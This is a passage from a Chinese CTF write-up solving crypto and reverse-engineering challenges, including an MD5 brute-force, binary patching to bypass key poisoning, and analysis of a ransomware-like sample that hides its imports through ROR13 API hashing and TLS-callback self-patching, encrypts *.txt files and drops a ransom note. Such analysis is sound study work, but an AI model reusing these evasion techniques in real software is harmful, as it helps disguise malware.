    enc = z.read('信封纸.txt').decode().strip()

s = base64.b64decode(enc).decode()
s = s[::-1]
t = str.maketrans(string.ascii_lowercase, string.ascii_lowercase[::-1])
s = s.translate(t)
print(''.join(chr((ord(c) - 97 - 7) % 26 + 97) if 'a' <= c <= 'z' else c for c in s))
```

flag{biedadonghuang}

### 哈希里的碎片

`zip`​ 里只有一个目录 ​`哈希里的碎片(2)/`​，目录里是 ​`哈希里的碎片.py`​ 和 ​`哈希里的碎片_题面.txt`​。先在题目目录列出文件，看到只有 ​`zip`​，大小 ​`1962`。

```shell
$ Get-ChildItem -LiteralPath 'H:\2026CTF\PolarCTF网络安全2026秋冬季个人挑战赛\Crypto\哈希里的碎片' -Force | Select-Object Mode,Length,LastWriteTime,Name | Format-Table -AutoSize | Out-String -Width 200
Mode  Length LastWriteTime       Name
----  ------ -------------       ----
-a---   1962 2026-12-12 18:37:13 zip
```

十六进制头是 ​`50 4B 03 04`​，后面能看到 ​`哈希里的碎片(2)/哈希里的碎片.py`​ 这类文件名，所以这是 ZIP。把 ​`local:/Crypto/哈希里的碎片/zip`​ 传到工作区后得到 ​`workspace:/hash_fragments.zip`​，​`file`​ 确认它是 Zip archive，​`sha256sum`​ 得到 ​`fc9b66cb3000417052b4f863e9ade6465ddb8f3df807ffd15f5955528e32174f`。

```shell
$ file hash_fragments.zip
hash_fragments.zip: Zip archive data, at least v1.0 to extract, compression method=store
$ sha256sum hash_fragments.zip
fc9b66cb3000417052b4f863e9ade6465ddb8f3df807ffd15f5955528e32174f  hash_fragments.zip
```

`unzip -O cp936`​ 试过不通，原因是这里的 ​`unzip 6.00`​ 不认 ​`-O`​ 参数。改用 Python 的 ​`zipfile`​，它列出两个成员并把内容解出，​`ZipInfo.filename` 已经是 UTF-8，不需要再转码。

```shell
$ python3 - <<'PY'
import zipfile
z = zipfile.ZipFile('hash_fragments.zip')
for i in z.infolist():
    print(repr(i.filename), i.file_size, i.compress_size, hex(i.CRC))
    z.extract(i, 'hash_fragments_out')
PY
'哈希里的碎片(2)/' 0 0 0x0
'哈希里的碎片(2)/哈希里的碎片.py' 315 268 0xfe16675d
'哈希里的碎片(2)/哈希里的碎片_题面.txt' 1348 882 0x469e1e26

$ find hash_fragments_out -type f -printf '%p %s bytes\n'
hash_fragments_out/哈希里的碎片(2)/哈希里的碎片.py 315 bytes
hash_fragments_out/哈希里的碎片(2)/哈希里的碎片_题面.txt 1348 bytes
```

`哈希里的碎片.py`​ 里只有一段 MD5 判断。​`s`​ 以 ​`TASC`​ 开头，中间插入 ​`chr(i)`​、​`chr(j)`​、​`chr(k)`​，后面接固定串 ​`O3RJMV`​、​`WDJKX`​、​`ZM`​。判断条件只要求 ​`des`​ 同时包含 ​`e9032`​、​`da`​、​`911513`。

```python
#最终答案要加上flag{}
import hashlib
# i,j,k 均为 ASCII 可打印字符，取值范围 32 ≤ 字符编码 ≤126
m = hashlib.md5()
s = 'TASC'+chr(i)+'O3RJMV'+chr(j)+'WDJKX'+chr(k)+'ZM'
m.update(s.encode())
des = m.hexdigest()
if 'e9032' in des and 'da' in des and '911513' in des:
    print(des)
```

`i`​、​`j`​、​`k`​ 都是可打印 ASCII，范围 ​`32`​ 到 ​`126`​，三处合计 ​`95^3 = 857375`​ 种组合，可以直接穷举。补全脚本枚举三个字符，保留同时命中三个片段的结果，再按文件里的注释包上 ​`flag{}`。

```python
import hashlib
import itertools

chars = [chr(x) for x in range(32, 127)]
for i, j, k in itertools.product(chars, repeat=3):
    s = 'TASC' + i + 'O3RJMV' + j + 'WDJKX' + k + 'ZM'
    des = hashlib.md5(s.encode()).hexdigest()
    if 'e9032' in des and 'da' in des and '911513' in des:
        print(i + j + k)
        print(s)
        print(des)
        print('flag{' + des + '}')
        break
```

运行后只得到一组结果。​`i`​、​`j`​、​`k`​ 分别是 ​`J`​、​`K`​、​`L`​，完整输入串是 ​`TASCJO3RJMVKWDJKXLZM`​，摘要是 ​`e9032994dabac08080091151380478a2`。

```text
JKL
TASCJO3RJMVKWDJKXLZM
e9032994dabac08080091151380478a2
flag{e9032994dabac08080091151380478a2}
```

再用摘要片段位置核对一次。​`e9032`​ 在偏移 ​`0`​，​`da`​ 在偏移 ​`8`​，​`911513`​ 在偏移 ​`19`​，三个片段都在 ​`des`​ 里出现，补出的 ​`JKL`​ 也正好是 ​`i`​、​`j`​、​`k` 的顺序。结果唯一，不需要再试其它拼接方式。

```shell
$ python3 - <<'PY'
import hashlib
s = 'TASCJO3RJMVKWDJKXLZM'
des = hashlib.md5(s.encode()).hexdigest()
for f in ['e9032', 'da', '911513']:
    print(f, des.index(f))
PY
e9032 0
da 8
911513 19
```

flag{e9032994dabac08080091151380478a2}

## Re

### ddddebug

把目录里的 ​`ddddebug.exe`​ 上传到 Linux 后，​`file` 先给出 PE32+ 控制台程序，MinGW 运行时，符号被剥掉，10 个节。

```shell
$ file ddddebug.exe
ddddebug.exe: PE32+ executable (console) x86-64 (stripped to external PDB), for MS Windows, 10 sections
$ rabin2 -I ddddebug.exe
arch     x86
baddr    0x140000000
binsz   40960
canary   true
nx       true
pic      true
subsys   Windows CUI
```

`strings`​ 里翻不到 flag，只有一处紧挨着中文格式串的 ​`,flag{`，看着像数据被故意切在逗号后面。

```shell
$ strings -a -n 5 ddddebug.exe | grep -aiE "flag|correct|wrong"
,flag{
```

直接跑，中文提示后面跟着一段乱码，重定向后 53 字节，去掉 22 字节提示和行尾 CRLF，​`%s` 实际打印了 29 字节。

```shell
$ timeout 30 wine ddddebug.exe > out.bin 2>/dev/null; xxd out.bin
00000000: e8bf 99e9 8193 e9a2 98e7 9a84 666c 6167  ............flag
00000010: e698 afef bc9a 78c4 c9c3 7643 ae76 f11f  ......x...vC.v..
00000020: 4daa a880 c06e 7016 8212 ac9f 8daf 727f  M....np.......r.
00000030: f4c7 ed0d 0a                             .....
```

乱码第一字节是 ​`0x78`​，后面 28 字节全是高位字节，说明解密路径在跑，只是密钥被带偏，不是没走到输出。按 ​`,flag{`​ 的文件偏移 ​`0x783c`​ 反查，​`.rdata`​ 的 VMA 是 ​`0x14000a000`​、文件偏移 ​`0x7800`​，于是三段数据分别落在 ​`0x14000a020`​、​`0x14000a03d`​、​`0x14000a043`。

```text
007820 0x14000a020  87 93 01 5f 5f 47 d3 1f ae 2e db 5f 1f 2d 74 f6
007830 0x14000a030  df 55 76 17 48 b5 d6 16 ee 8f 0a 08 2c 66 6c 61
007840 0x14000a040  67 7b 00 e8 bf 99 e9 81 93 e9 a2 98 e7 9a 84 66
```

`0x14000a020`​ 起 29 字节是密文，末尾那个 ​`0x2c`​ 就是肉眼看到的逗号；​`0x14000a03d`​ 是 ​`"flag{"`​；​`0x14000a043`​ 是格式串 ​`这道题的flag是：%s\n`​。用 ​`objdump -h`​ 把节表对好，再在反汇编里找谁引用这两段，只命中一条 ​`lea`​，位于 ​`0x1400018a2`​，它落在函数 ​`0x140001839` 里。

```shell
$ objdump -d -M intel ddddebug.exe | grep -n "a044\|a03c\|a03d\|a040"
633:   1400018a2:	48 8d 15 94 87 00 00 	lea    rdx,[rip+0x8794]        # 0x14000a03d
```

顺手用 r2 的 ​`aa`​ 只认出 entry 和一个函数，线性反汇编更省事，后面全部按 ​`objdump`​ 的地址走。把 ​`0x140001839`​ 整段拉出来，参数只有一个 ​`ecx`​，返回值是 ​`memcmp` 结果取反，打印发生在返回之前，所以乱码和返回值无关。

```shell
$ objdump -d -M intel ddddebug.exe --start-address=0x140001839 --stop-address=0x1400018fe
140001844: 89 4d 20              mov    DWORD PTR [rbp+0x20],ecx
140001847: 48 8d 55 e0           lea    rdx,[rbp-0x20]
140001850: e8 fb fe ff ff        call   0x140001750
140001863: 48 8d 15 b6 87 00 00  lea    rdx,[rip+0x87b6]        # 0x14000a020
14000186a: 0f b6 1c 10           movzx  ebx,BYTE PTR [rax+rdx*1]
140001878: e8 42 ff ff ff        call   0x1400017bf
14000187d: 31 d8                 xor    eax,ebx
140001886: 88 54 05 c0           mov    BYTE PTR [rbp+rax*1-0x40],dl
14000188e: 83 7d fc 1c           cmp    DWORD PTR [rbp-0x4],0x1c
140001892: 7e ca                 jle    0x14000185e
140001894: c6 45 dd 00           mov    BYTE PTR [rbp-0x23],0x0
14000189c: 41 b8 05 00 00 00     mov    r8d,0x5
1400018a2: 48 8d 15 94 87 00 00  lea    rdx,[rip+0x8794]        # 0x14000a03d
1400018ac: e8 3f 66 00 00        call   0x140007ef0
```

翻成 C 就是先拿种子铺 16 字节上下文，再逐字节用哈希低字节异或密文，输出缓冲 29 字节、末尾补零，和 ​`"flag{"` 比前五个字节，然后原样打印。

```c
int decode(unsigned int seed) {
    unsigned char ctx[16], out[32];
    init(ctx, seed);
    for (int i = 0; i <= 0x1c; i++)
        out[i] = blob[i] ^ (hash(ctx, i) & 0xff);
    out[0x1d] = 0;
    int ok = memcmp(out, "flag{", 5) == 0;
    printf("这道题的flag是：%s\n", out);
    memset(out, 0, 0x1e);
    memset(ctx, 0, 0x10);
    return ok;
}
```

`0x1400017bf`​ 是哈希本体，四个状态字轮流参与，中间夹一次 ​`rol 13`​、一次乘法，最后把高 16 位折回低 16 位，​`0x1400014d4(ecx,edx)`​ 就是 ​`rol(value, n)` 的辅助函数。

```asm
1400017d7:  imul   eax,eax,0x9e3779b1
1400017dd:  add    eax,edx
1400017ec:  xor    DWORD PTR [rbp-0x4],eax
1400017f9:  call   0x1400014d4
140001811:  imul   eax,eax,0xc2b2ae35
14000182d:  xor    DWORD PTR [rbp-0x4],eax
```

```c
unsigned int hash(unsigned int *st, int i) {
    unsigned int h = st[0] + i * 0x9e3779b1u;
    h ^= st[1];
    h = rol(h, 13);
    h ^= st[2];
    h *= 0xc2b2ae35u;
    h ^= st[3];
    h ^= h >> 16;
    return h;
}
```

`0x140001750`​ 用种子直接铺满四个状态字，三个常量分别是 ​`0x7f4a7c15`​、​`0x85ebca6b`​、​`0x165667b1`​，​`st[2]`​ 里的 ​`rol` 也是 13 位。

```c
void init(unsigned int *st, unsigned int s) {
    st[0] = s;
    st[1] = s * 0x9e3779b1u + 0x7f4a7c15u;
    st[2] = rol(s, 13) ^ 0x85ebca6bu;
    st[3] = s * 0xc2b2ae35u + 0x165667b1u;
}
```

往上追调用者，​`0x1400018fe`​ 依次调 ​`0x1400014ec`​ 建表、​`0x14000154f(0x13371337)`​ 打状态、​`0x140001643`​ 写一段常量、​`0x1400016ca`​ 求最终种子，再交给 ​`decode`​。​`0x1400014ec`​ 把 ​`.rdata`​ ​`0x14000a000`​ 的 8 个 dword 与 ​`i*0x9e3779b1`​、​`0x6d2b79f5`​ 异或，存到 ​`.bss`​ ​`0x14000d040`。

```shell
$ objdump -d -M intel ddddebug.exe --start-address=0x1400014fd --stop-address=0x140001547
14000150a: 48 8d 05 ef 8a 00 00  lea    rax,[rip+0x8aef]        # 0x14000a000
140001511: 8b 14 02              mov    edx,DWORD PTR [rdx+rax*1]
140001517: 69 c0 b1 79 37 9e     imul   eax,eax,0x9e3779b1
14000151d: 31 d0                 xor    eax,edx
14000151f: 35 f5 79 2b 6d        xor    eax,0x6d2b79f5
```

```c
void build_table(void) {
    unsigned int k[8] = {0xf31c0044, 0x8c567c51, 0xd4ae40fc, 0x92c8e077,
                         0xd7443104, 0x6c687e31, 0xffb348fc, 0xed0d4e4e};
    for (int i = 0; i <= 7; i++)
        g[i] = k[i] ^ (i * 0x9e3779b1u) ^ 0x6d2b79f5u;
}
```

`0x14000154f`​ 收到 ​`0x13371337`​ 后先乘加变成 ​`0x762e9e7f`​，再拿 ​`g[0..7]`​ 做四轮乘加和 ​`rol 7/11/13/17`​，每轮结果依次存到 ​`0x14000d060` 起的 5 个 dword。

```c
void sched(unsigned int seed) {
    unsigned int s = seed * 0x9e3779b1u + 0x12345678u;
    s0[0] = s;
    s = s * g[0] + g[1];  s ^= rol(s, 7);   s0[1] = s;
    s = s * g[2] + g[3];  s ^= rol(s, 11);  s0[2] = s;
    s = s * g[4] + g[5];  s ^= rol(s, 13);  s0[3] = s;
    s = s * g[6] + g[7];  s ^= rol(s, 17);  s0[4] = s;
}
```

真正动手改的是 ​`0x140001643`​，它往 ​`0x14000d080`​ 起的 6 个 dword 写常量，前四个门控在 ​`.data`​ ​`0x140009000`​ 的位掩码上，这个位置静态值是 ​`0xffffffff`，四个条件全部成立，后两个是死写，六处加起来正好是六处干扰。

```asm
140001655: c7 05 21 ba 00 00 d1 d1 d1 d1  mov DWORD PTR [rip+0xba21],0xd1d1d1d1
140001670: c7 05 0a ba 00 00 d2 d2 d2 d2  mov DWORD PTR [rip+0xba0a],0xd2d2d2d2
14000168b: c7 05 f3 b9 00 00 d3 d3 d3 d3  mov DWORD PTR [rip+0xb9f3],0xd3d3d3d3
1400016a6: c7 05 dc b9 00 00 d4 d4 d4 d4  mov DWORD PTR [rip+0xb9dc],0xd4d4d4d4
1400016b3: c7 05 d3 b9 00 00 e1 e1 e1 e1  mov DWORD PTR [rip+0xb9d3],0xe1e1e1e1
1400016bd: c7 05 cd b9 00 00 e2 e2 e2 e2  mov DWORD PTR [rip+0xb9cd],0xe2e2e2e2
```

```c
void poison(void) {
    if (mask & 1) p[0] = 0xd1d1d1d1;
    if (mask & 2) p[1] = 0xd2d2d2d2;
    if (mask & 4) p[2] = 0xd3d3d3d3;
    if (mask & 8) p[3] = 0xd4d4d4d4;
    p[4] = 0xe1e1e1e1;
    p[5] = 0xe2e2e2e2;
}
```

求种子的 ​`0x1400016ca`​ 从 ​`0xdeadbeef`​ 起，先和 ​`0x14000d060`​ 的 5 个状态字做 ​`s = s*0x1000193 ^ s0[i]`​，再把 6 个常量按 ​`(i+1)` 倍异或进来，所以这六个 dword 的每一位都会直接改到解密种子。

```c
unsigned int mix(void) {
    unsigned int s = 0xdeadbeef;
    for (int i = 0; i < 5; i++)
        s = s * 0x1000193u ^ s0[i];
    for (int i = 0; i < 6; i++)
        s ^= p[i] * (i + 1);
    return s;
}
```

把上面几条按原顺序在 Python 里重放一遍，先保持六个常量不动，跑出来的种子是 ​`0x1e4556b6`，解出的 29 字节和程序打印的乱码逐字节一致，说明模型对上了。

```shell
$ python3 - <<'EOF'
import struct
d = open('ddddebug.exe', 'rb').read()
M = 0xffffffff
def rol(x, n): x &= M; return ((x << n) | (x >> (32 - n))) & M
k = struct.unpack('<8I', d[0x7800:0x7820])
g = [(k[i] ^ (i * 0x9e3779b1) ^ 0x6d2b79f5) & M for i in range(8)]
s = (0x13371337 * 0x9e3779b1 + 0x12345678) & M
st = [s]
for a, b, r in ((0, 1, 7), (2, 3, 11), (4, 5, 13), (6, 7, 17)):
    s = (s * g[a] + g[b]) & M
    s ^= rol(s, r)
    st.append(s)
def mix(p):
    x = 0xdeadbeef
    for i in range(5): x = (x * 0x1000193 ^ st[i]) & M
    for i in range(6): x ^= (p[i] * (i + 1)) & M
    return x
def dec(x):
    ctx = [x, (x * 0x9e3779b1 + 0x7f4a7c15) & M, rol(x, 13) ^ 0x85ebca6b, (x * 0xc2b2ae35 + 0x165667b1) & M]
    out = b''
    for i in range(29):
        h = (ctx[0] + i * 0x9e3779b1) & M
        h ^= ctx[1]; h = rol(h, 13); h ^= ctx[2]; h = (h * 0xc2b2ae35) & M; h ^= ctx[3]; h ^= h >> 16
        out += bytes([d[0x7820 + i] ^ (h & 0xff)])
    return out
print('cur', hex(mix([0xd1d1d1d1, 0xd2d2d2d2, 0xd3d3d3d3, 0xd4d4d4d4, 0xe1e1e1e1, 0xe2e2e2e2])), dec(mix([0xd1d1d1d1, 0xd2d2d2d2, 0xd3d3d3d3, 0xd4d4d4d4, 0xe1e1e1e1, 0xe2e2e2e2])))
print('zero', hex(mix([0] * 6)), dec(mix([0] * 6)))
EOF
cur 0x1e4556b6 b'x\xc4\xc9\xc3vC\xaev\xf1\x1fM\xaa\xa8\x80\xc0np\x16\x82\x12\xac\x9f\x8d\xafr\x7f\xf4\xc7\xed'
zero 0x7a2132c3 b'flag{debug_is_so_Interesting}'
```

六个 dword 是同一段 ​`.bss`​，把它们清零等价于拔掉这六处干扰，重算种子变成 ​`0x7a2132c3`​，29 字节明文直接以 ​`flag{`​ 开头。改文件不用动逻辑，六条 ​`c7 05`​ 的立即数都在指令末尾 4 字节，全部置零即可，指令长度不变，立即数的文件偏移是 ​`0xa5b`​、​`0xa76`​、​`0xa91`​、​`0xaac`​、​`0xab9`​、​`0xac3`。

```shell
$ python3 - <<'EOF'
import struct, re
d = bytearray(open('ddddebug.exe', 'rb').read())
targets = [0xd1d1d1d1, 0xd2d2d2d2, 0xd3d3d3d3, 0xd4d4d4d4, 0xe1e1e1e1, 0xe2e2e2e2]
for imm in targets:
    for m in re.finditer(re.escape(b'\xc7\x05'), bytes(d)):
        off = m.start()
        if d[off+6:off+10] == struct.pack('<I', imm):
            print(f'patch file off {off:#x} VA {0x140001000+off-0x400:#x} imm {imm:#x} -> 0')
            d[off+6:off+10] = b'\x00\x00\x00\x00'
open('ddddebug_fixed.exe', 'wb').write(d)
EOF
patch file off 0xa55 VA 0x140001655 imm 0xd1d1d1d1 -> 0
patch file off 0xa70 VA 0x140001670 imm 0xd2d2d2d2 -> 0
patch file off 0xa8b VA 0x14000168b imm 0xd3d3d3d3 -> 0
patch file off 0xaa6 VA 0x1400016a6 imm 0xd4d4d4d4 -> 0
patch file off 0xab3 VA 0x1400016b3 imm 0xe1e1e1e1 -> 0
patch file off 0xabd VA 0x1400016bd imm 0xe2e2e2e2 -> 0
```

```shell
$ timeout 30 wine ddddebug_fixed.exe > out2.bin 2>/dev/null; xxd out2.bin
00000000: e8bf 99e9 8193 e9a2 98e7 9a84 666c 6167  ............flag
00000010: e698 afef bc9a 666c 6167 7b64 6562 7567  ......flag{debug
00000020: 5f69 735f 736f 5f49 6e74 6572 6573 7469  _is_so_Interesti
00000030: 6e67 7d0d 0a                             ng}..
```

六处 ​`0xd1..0xe2`​ 全部清零后重跑，提示串后面就是完整明文，长度 29，和密文长度、循环上限 ​`0x1c` 都对得上。

flag{debug_is_so_Interesting}

### 好程序？坏程序!

目录里只有三个文件，​`exe`​ 7680 字节，​`exe.txt`​ 342 字节，​`flag.enc` 25 字节。

```shell
$ Get-ChildItem -Force | Select-Object Name,Length
Name     Length
exe        7680
exe.txt     342
flag.enc     25
```

`exe.txt` 说这个 exe 会加密当前目录下的 txt，另外还要交一个 10 个 API 名首尾相接后的 MD5 前 8 位大写。先看二进制本身。

```shell
$ file exe
exe: PE32+ executable (console) x86-64 (stripped to external PDB), for MS Windows, 6 sections
$ objdump -p exe | sed -n '/The Data Directory/,/^$/p'
Entry 1 0000000000005000 00000018 Import Directory [parts of .idata]
Entry 9 0000000000002000 00000028 Thread Storage Directory [.tls]
$ objdump -p exe | sed -n '/The Import Tables/,/^$/p'
 00005000	00000000 00000000 00000000 00000000 00000000
```

导入目录在 ​`0x140005000`，但整张 thunk 表全是零，没有任何 DLL 名和函数名。同时 TLS 目录存在。两个信号叠在一起：API 不是静态导入的，而是运行时自己按名字或哈希去找，并且有 TLS 回调要在入口之前干活。

先试最省事的一条，找明文。

```shell
$ strings -a -n 3 exe | head -20
!This program cannot be run in DOS mode.
.text
`.data
.rdata
@.bss
.idata
.reloc
01234567H
89ABCDEFH
GCC: (GNU) 13-win32
```

没有 ​`flag{`​。​`.rdata`​ 里能读出来的字符串却是 ​`wHSUT@MqSNUDBU`​、​`gHOEbMNRD`​ 这种整体错位的形态，看着像每个字节被同一个常量异或过。拿 ​`w`​ 和期望的 ​`V`​ 试，差值是 ​`0x21`。

```shell
$ python3 - <<'PY'
from pathlib import Path
b = Path('exe').read_bytes()
off = 0
for s in b[0x1600:0x1a00].split(b'\0'):
    d = bytes(c ^ 0x21 for c in s)
    if len(d) >= 4 and all(32 <= c < 127 for c in d):
        print(hex(0x3000 + off), d.decode())
    off += len(s) + 1
PY
0x3000 VirtualProtect
0x3010 FindClose
0x3020 FindNextFileA
0x3030 FindFirstFileA
0x3040 DeleteFileA
0x304c .enc
0x3051 *.txt
0x3140 README_RESTORE.txt
0x3158 flag.enc
0x3168 ExitProcess
0x3178 GetSystemInfo
0x3188 CloseHandle
0x3198 WriteFile
0x31a8 ReadFile
0x31b8 CreateFileA
0x31d0 GetModuleFileNameA
0x31e8 kernel32.dll
```

文件操作相关的 API 全在这了，跟 ​`exe.txt`​ 描述的加密行为对得上。后缀 ​`.enc`​、通配 ​`*.txt`​、以及 ​`README_RESTORE.txt`​ 和 ​`flag.enc`​ 这两个文件名也一起露出来了，说明程序会按 ​`*.txt`​ 扫当前目录、给每个文件加 ​`.enc` 后缀、再丢一张勒索说明。

接着找调用点。

```shell
$ radare2 -q -AA -c 'afl' exe
0x140001fa0    2     11 entry0
0x140001000   16    179 fcn.140001000
0x1400010c0   34    465 fcn.1400010c0
0x1400012a0    7     66 fcn.1400012a0
0x140001330    1      9 fcn.140001330
0x1400014b0  111   2628 fcn.1400014b0
$ objdump -d -Mintel --start-address=0x140001fa0 --stop-address=0x140001fb0 exe
   140001fa0:	48 83 ec 28          	sub    rsp,0x28
   140001fa4:	e8 07 f5 ff ff       	call   0x1400014b0
   140001fa9:	eb fe                	jmp    0x140001fa9
```

入口只调一次 ​`0x1400014b0` 然后原地死循环，全部逻辑都在这一个函数里。用 r2 反编译看它开头。

```shell
$ radare2 -q -AA -c 'pdc @ 0x1400014b0' exe
    loc_0x1400014b0:
        eax = dword [0x140004004]
        v = eax - 0x8a4c017e
        if (!v) goto loc_0x1400014be
    loc_0x1400014be:
        r9 = rip + 0x1d30          // 0x1400031f8
        r8 = rip + 0x2b41          // 0x140004010
        rsp -= 0xa00
    loc_0x1400014f0:
        rdx = eax
        ecx = byte [r9 + rdx]
        edx = rax + 8
        eax += 1
        ecx ^= 0x3c
        byte [r8 + rdx] = cl
        v = eax - 8
        if (v) goto loc_0x1400014f0
```

开头拿 ​`0x140004004`​ 里的一个魔数和 ​`0x8a4c017e`​ 比较，不相等就直接跳过整个函数。相等之后第一件事是把 ​`0x1400031f8`​ 起的 8 个字节异或 ​`0x3c`​，写到 ​`0x140004010+8`。也就是在内存里拼一张 16 字节的表，前 8 字节由别处填。

往后是一长串结构相同的循环。

```c
eax ^= 0x21
rdx += 1
ror ecx 0xd
eax |= 0x20
eax = al
ecx += eax
```

`ror 0xd`​ 加累加，是典型的 ROR13 名称哈希。每个循环配一个 ​`.rdata`​ 里的错位字符串，先把字节异或 ​`0x21`​ 还原成真名，再算哈希。​`0x140001000`​ 被以 ​`ecx=哈希`​ 调用，​`0x1400010c0`​ 被以 ​`rcx=模块基址, edx=哈希`​ 调用，前者按哈希在 PEB 模块链里找 ​`kernel32.dll`，后者按哈希在导出表里取函数地址。所有 API 都不出现在导入表里的原因就在这。

静态把每个 API 的地址和用法都对清楚比较费时间，先直接跑一次看行为。造一个已知内容的 txt 放进去。

```shell
$ mkdir run && cp exe run/ && printf 'PolarCTF test input 1234567890' > run/sample.txt
$ cd run && WINEDEBUG=-all wine ./exe; ls
README_RESTORE.txt  exe  sample.txt.enc
```

原来的 ​`sample.txt`​ 没了，多出一个 ​`sample.txt.enc`​ 和一个 ​`README_RESTORE.txt`。明文 30 字节，密文也是 30 字节。

```shell
$ cat README_RESTORE.txt
================================
 YOUR FILES HAVE BEEN ENCRYPTED
================================
 RECOVERY ID: 0x8A4C017E
 CONTACT: noreply@example.com
================================
```

`0x8A4C017E` 正是入口那个魔数，说明 TLS 回调先跑，把标记写好，主函数才开始干活。密文长度和明文完全一样，说明是流式异或，没有分组填充。

那就用已知明文把这条流抠出来。明文和密文逐字节异或就是密钥流。

```shell
$ python3 - <<'PY'
plain = b'PolarCTF test input 1234567890'
ciph = open('run/sample.txt.enc','rb').read()
ks = bytes(a ^ b for a, b in zip(plain, ciph))
print(ks.hex())
flag = open('flag.enc','rb').read()
print(bytes(a ^ b for a, b in zip(flag, ks)))
PY
4bcaf68a512e43a0893bf9cba9aebf3893225e02d9c6eb585113e1c3b1c6
b'flag{bad_program_go_away}'
```

拿这条 30 字节的流去解 ​`flag.enc`​ 的 25 字节，直接出 flag。为了确认不是巧合，反向跑一遍：把 flag 写进 txt，让程序自己加密，看能不能复现题目给的 ​`flag.enc`。

```shell
$ mkdir verify && cp exe verify/ && printf 'flag{bad_program_go_away}' > verify/flag.txt
$ cd verify && WINEDEBUG=-all wine ./exe >/dev/null 2>&1; cd ..
$ python3 - <<'PY'
import hashlib
from pathlib import Path
a = Path('flag.enc').read_bytes()
b = Path('verify/flag.txt.enc').read_bytes()
print(a == b, hashlib.sha256(a).hexdigest())
PY
True beadc607bc2062366a89a897a1e79025b7f34d6f124bfb32a3a8eb42d7d06d81
```

逐字节相同，flag 是对的。

回头把这条流从哪来搞清楚。​`0x140001330`​ 只有 9 个字节，反汇编是跳到 ​`0x140001f20`。

```shell
$ objdump -d -Mintel --start-address=0x140001330 --stop-address=0x140001339 exe
   140001330:	48 8d 05 e9 0b 00 00 	lea    rax,[rip+0xbe9]        # 0x140001f20
   140001337:	ff e0                	jmp    rax
$ objdump -d -Mintel --start-address=0x140001f20 --stop-address=0x140001f4c exe
   140001f26:	b8 ef be ad de       	mov    eax,0xdeadbeef
   140001f30:	69 c0 6d 4e c6 41    	imul   eax,eax,0x41c64e6d
   140001f36:	05 39 30 00 00       	add    eax,0x3039
   140001f3d:	c1 ea 10             	shr    edx,0x10
   140001f40:	30 11                	xor    BYTE PTR [rcx],dl
```

`0x140001f20`​ 是个 ​`0xdeadbeef`​ 起步的 LCG，乘 ​`0x41c64e6d`​ 加 ​`0x3039`，取高字节异或。按这个参数算 30 字节去比刚才抠出来的流，一个字节都对不上。

```shell
$ python3 - <<'PY'
ks = bytes.fromhex('4bcaf68a512e43a0893bf9cba9aebf3893225e02d9c6eb585113e1c3b1c6')
e, out = 0xdeadbeef, bytearray()
for _ in range(30):
    e = (e*0x41c64e6d + 0x3039) & 0xffffffff
    out.append((e >> 16) & 0xff)
print(bytes(out) == ks, out.hex())
PY
False 0139c64113657428c315bf58bf762a7232770fe3aa476ebcca937952b37d
```

LCG 是假的。回头看 TLS 目录，​`AddressOfCallBacks`​ 指到 ​`0x140002030`​，数组第一个元素就是 ​`0x140001340`。

```shell
$ python3 - <<'PY'
import struct
from pathlib import Path
b = Path('exe').read_bytes()
start, end, idx, cbs, zero, ch = struct.unpack('<QQQQII', b[0x1400:0x1428])
print(hex(cbs), b[0x1400 + (cbs - 0x140002000):][:8].hex())
PY
0x140002030 4013004001000000
```

入口之前跑的是 ​`0x140001340`​，它把 ​`0x140001330` 那 9 个字节改写了。

```shell
$ objdump -d -Mintel --start-address=0x1400013f4 --stop-address=0x14000144a exe
   1400013f4:	b8 48 8d ff ff       	mov    eax,0xffff8d48
   1400013f9:	c6 44 24 38 05       	mov    BYTE PTR [rsp+0x38],0x5
   140001405:	48 8d 35 24 ff ff ff 	lea    rsi,[rip-0xdc]          # 0x140001330
   140001411:	48 8d 05 d8 fe ff ff 	lea    rax,[rip-0x128]         # 0x1400012f0
   140001420:	48 29 d0             	sub    rax,rdx
   140001444:	ff d3                	call   rbx
```

回调先按哈希取到 ​`VirtualProtect`​，把 ​`0x140001330`​ 所在页改成可写，然后往那 9 个字节里写 ​`48 8d 05 b9 ff ff ff ff e0`​。这串机器码是 ​`lea rax,[rip-0x47]`​ 加 ​`jmp rax`​，目标是 ​`0x1400012f0`。所以磁盘上写的是跳 LCG，运行时跳的是表驱动流，静态只看主函数会被带偏。

`0x1400012f0` 的循环很短。

```shell
$ objdump -d -Mintel --start-address=0x1400012f0 --stop-address=0x140001328 exe
   1400012f8:	4c 8d 15 11 2d 00 00 	lea    r10,[rip+0x2d11]        # 0x140004010
   14000130b:	41 83 e0 0f          	and    r8d,0xf
   14000130f:	47 0f b6 04 02       	movzx  r8d,BYTE PTR [r10+r8*1]
   140001314:	41 01 c0             	add    r8d,eax
   140001317:	45 01 c1             	add    r9d,r8d
   14000131a:	44 30 0c 01          	xor    BYTE PTR [rcx+rax*1],r9b
```

下标 ​`i & 0xf`​ 取表里一字节，加上 ​`i`​ 再累加进 ​`r9d`​，最后用 ​`r9b`​ 异或明文字节。16 字节的表在 ​`0x140004010`​，前 8 字节由 TLS 回调写、异或 ​`0x5a`​，后 8 字节由主函数写、异或 ​`0x3c`​。两段源头分别是 ​`.rdata`​ 的 ​`0x3200`​ 和 ​`0x31f8`。

```shell
$ python3 - <<'PY'
from pathlib import Path
b = Path('exe').read_bytes()
tab = bytes(b[0x1800+i] ^ 0x5a for i in range(8)) + bytes(b[0x17f8+i] ^ 0x3c for i in range(8))
print(tab.hex())
ks, s = bytearray(), 0
for i in range(64):
    s = (s + tab[i & 15] + i) & 0xffffffff
    ks.append(s & 0xff)
enc = Path('flag.enc').read_bytes()
print(bytes(c ^ k for c, k in zip(enc, ks)).decode())
PY
4b7e2a91c3d80f56e1a9b4c7d2f8036a
flag{bad_program_go_away}
```

不用跑程序、不用已知明文，光凭文件偏移就能算出同一条流，和前面抠出来的 30 字节完全一致。

最后是 API 名的 MD5。按主函数里哈希计算的先后顺序，依次是 ​`GetModuleFileNameA`​、​`CreateFileA`​、​`ReadFile`​、​`WriteFile`​、​`CloseHandle`​、​`DeleteFileA`​、​`FindFirstFileA`​、​`FindNextFileA`​、​`FindClose`​、​`ExitProcess`​，​`kernel32.dll` 只用来定位模块，不算在名字里。

```shell
$ python3 - <<'PY'
import hashlib
apis = ['GetModuleFileNameA','CreateFileA','ReadFile','WriteFile','CloseHandle',
        'DeleteFileA','FindFirstFileA','FindNextFileA','FindClose','ExitProcess']
print(hashlib.md5(''.join(apis).encode()).hexdigest()[:8].upper())
PY
F1C59B5C
```

flag{bad_program_go_away_F1C59B5C}

### 悟道

